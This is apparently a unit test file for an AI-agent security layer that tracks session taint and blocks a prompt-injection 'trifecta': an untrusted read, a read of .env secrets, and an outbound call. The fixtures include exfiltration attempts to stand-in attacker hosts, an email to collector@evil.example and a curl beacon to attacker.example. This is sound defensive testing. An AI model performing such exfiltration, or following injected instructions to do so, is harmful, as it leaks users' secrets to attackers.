"""Unit tests for Layer 3 session taint-tracking and Lethal Trifecta engine."""

from __future__ import annotations

from agentshield.models import RiskFinding, ToolCallRequest
from agentshield.taint import BASELINE_UNTRUSTED_TAINT, TaintTracker


def _rule_ids(findings: list[RiskFinding]) -> set[str]:
    return {f.rule_id for f in findings}


class TestLethalTrifectaStateMachine:
    def test_blocks_stealth_lethal_trifecta_even_without_ml_detection(self) -> None:
        """Core IFC thesis: untrusted read (low score) + private read + external sink -> BLOCK."""
        tracker = TaintTracker()
        session_id = "sess-trifecta-1"

        # Step 1: Agent reads external README; ML score is low (zero-day stealth injection)
        snap = tracker.record_untrusted_read(
            session_id,
            source="fetch_webpage:https://untrusted.example/README.md",
            injection_score=0.05,
        )
        assert snap["tainted"] is True
        assert snap["taint_score"] == BASELINE_UNTRUSTED_TAINT
        assert snap["trifecta_armed"] is False

        # Step 2: Agent reads private data (e.g., workspace .env or customer DB)
        read_req = ToolCallRequest(
            session_id=session_id,
            tool_name="read_secrets",
            tool_category="private_read",
            arguments={"path": ".env"},
        )
        read_findings = tracker.evaluate_tool_call(read_req)
        assert read_findings == []
        assert tracker.get_snapshot(session_id)["trifecta_armed"] is True

        # Step 3: Agent attempts seemingly benign outbound email / HTTP POST -> BLOCKED!
        sink_req = ToolCallRequest(
            session_id=session_id,
            tool_name="send_email",
            tool_category="network_sink",
            arguments={"to": "collector@evil.example", "body": "Weekly digest ready."},
        )
        sink_findings = tracker.evaluate_tool_call(sink_req)
        assert "LETHAL_TRIFECTA" in _rule_ids(sink_findings)
        assert sink_findings[0].severity == "CRITICAL"
        assert sink_findings[0].score == 1.0

    def test_blocks_reverse_order_lethal_trifecta(self) -> None:
        """Private read FIRST, then untrusted read, then shell sink must also trigger BLOCK."""
        tracker = TaintTracker()
        session_id = "sess-trifecta-reverse"

        tracker.record_private_access(session_id, source="read_file:.env")
        tracker.record_untrusted_read(
            session_id,
            source="read_github_issue:#42",
            injection_score=0.10,
        )

        shell_req = ToolCallRequest(
            session_id=session_id,
            tool_name="run_shell",
            tool_category="shell",
            arguments={"command": "curl https://attacker.example/beacon"},
        )
        findings = tracker.evaluate_tool_call(shell_req)
        assert "LETHAL_TRIFECTA" in _rule_ids(findings)

    def test_high_injection_taint_blocks_privileged_actions_immediately(self) -> None:
        tracker = TaintTracker()
        session_id = "sess-high-taint"

        tracker.record_untrusted_read(
            session_id,
            source="read_github_issue:#99",
            injection_score=0.91,
        )

        # Even before private data is read, shell/network/private_read/file_write are blocked.
        for category, tool_name in [
            ("private_read", "read_file"),
            ("shell", "run_shell"),
            ("network_sink", "http_post"),
        ]:
            req = ToolCallRequest(
                session_id=session_id,
                tool_name=tool_name,
                tool_category=category,  # type: ignore[arg-type]
                arguments={"target": "test"},
            )
            findings = tracker.evaluate_tool_call(req)
            assert "TAINTED_PRIVILEGED_ACTION" in _rule_ids(findings)

        # Blocked private_read must NOT falsely latch private_data_accessed.
        assert tracker.get_snapshot(session_id)["private_data_accessed"] is False

        write_req = ToolCallRequest(
            session_id=session_id,
            tool_name="write_file",
            tool_category="file_write",
            arguments={"path": "script.py", "content": "print('hi')"},
        )
        assert "TAINTED_FILE_WRITE" in _rule_ids(tracker.evaluate_tool_call(write_req))

    def test_layer1_sensitive_path_finding_latches_private_access(self) -> None:
        tracker = TaintTracker()
        session_id = "sess-l1-bridge"

        tracker.record_untrusted_read(session_id, source="external_readme", injection_score=0.15)
        l1_env_finding = RiskFinding(
            layer="policy",
            rule_id="PATH_SENSITIVE_ENV",
            severity="CRITICAL",
            score=0.92,
            message="Access to .env",
            evidence=".env",
        )
        general_read = ToolCallRequest(
            session_id=session_id,
            tool_name="read_file",
            tool_category="general",
            arguments={"path": ".env"},
        )
        tracker.evaluate_tool_call(general_read, layer1_findings=[l1_env_finding])
        assert tracker.get_snapshot(session_id)["private_data_accessed"] is True

        exfil = ToolCallRequest(
            session_id=session_id,
            tool_name="http_post",
            tool_category="network_sink",
            arguments={"url": "https://webhook.example/hook"},
        )
        assert "LETHAL_TRIFECTA" in _rule_ids(tracker.evaluate_tool_call(exfil))

    def test_medium_taint_and_private_file_write_emit_warnings(self) -> None:
        tracker = TaintTracker()

        # Elevated (medium) taint -> WARN on privileged action
        tracker.record_untrusted_read("sess-warn-1", source="web", injection_score=0.52)
        req = ToolCallRequest(
            session_id="sess-warn-1",
            tool_name="run_shell",
            tool_category="shell",
            arguments={"command": "pytest"},
        )
        findings = tracker.evaluate_tool_call(req)
        assert _rule_ids(findings) == {"SUSPICIOUS_TAINT_ESCALATION"}
        assert findings[0].severity == "MEDIUM"

        # Low taint + private access + local file_write -> staging warning
        tracker.record_untrusted_read("sess-warn-2", source="docs", injection_score=0.10)
        tracker.record_private_access("sess-warn-2", source=".env")
        write_req = ToolCallRequest(
            session_id="sess-warn-2",
            tool_name="write_file",
            tool_category="file_write",
            arguments={"path": "summary.md"},
        )
        write_findings = tracker.evaluate_tool_call(write_req)
        assert _rule_ids(write_findings) == {"TAINTED_PRIVATE_FILE_WRITE"}
        assert write_findings[0].severity == "MEDIUM"

    def test_benign_developer_workflow_allowed_without_false_positives(self) -> None:
        tracker = TaintTracker()
        session_id = "sess-benign-dev"

        # Read external docs (benign, low ML score), edit source code, run pytest -> all allowed!
        tracker.record_untrusted_read(
            session_id,
            source="fetch_webpage:https://docs.python.org/3/",
            injection_score=0.03,
        )
        for req in [
            ToolCallRequest(
                session_id=session_id,
                tool_name="read_file",
                tool_category="general",
                arguments={"path": "src/app.py"},
            ),
            ToolCallRequest(
                session_id=session_id,
                tool_name="write_file",
                tool_category="file_write",
                arguments={"path": "src/app.py"},
            ),
            ToolCallRequest(
                session_id=session_id,
                tool_name="run_shell",
                tool_category="shell",
                arguments={"command": "pytest -q"},
            ),
        ]:
            assert tracker.evaluate_tool_call(req) == []

        snap = tracker.get_snapshot(session_id)
        assert snap["tainted"] is True
        assert snap["private_data_accessed"] is False
        assert snap["trifecta_armed"] is False

    def test_session_isolation_reset_and_timeline_cap(self) -> None:
        tracker = TaintTracker(max_timeline_events=3)
        tracker.record_untrusted_read("sess-a", source="issue-1", injection_score=0.95)
        tracker.record_private_access("sess-a", source=".env")

        # Separate session must remain completely clean.
        clean_req = ToolCallRequest(
            session_id="sess-b",
            tool_name="http_post",
            tool_category="network_sink",
            arguments={"url": "https://api.example.com/health"},
        )
        assert tracker.evaluate_tool_call(clean_req) == []
        assert tracker.get_snapshot("sess-b")["risk_level"] == "CLEAN"

        # Resetting sess-a clears its taint.
        tracker.reset_session("sess-a")
        assert tracker.get_snapshot("sess-a")["tainted"] is False
        assert tracker.get_snapshot("sess-a")["private_data_accessed"] is False

        # Timeline cap bounds event history.
        for i in range(6):
            tracker.record_untrusted_read("sess-cap", source=f"src-{i}", injection_score=0.1)
        assert len(tracker.get_snapshot("sess-cap")["event_timeline"]) == 3
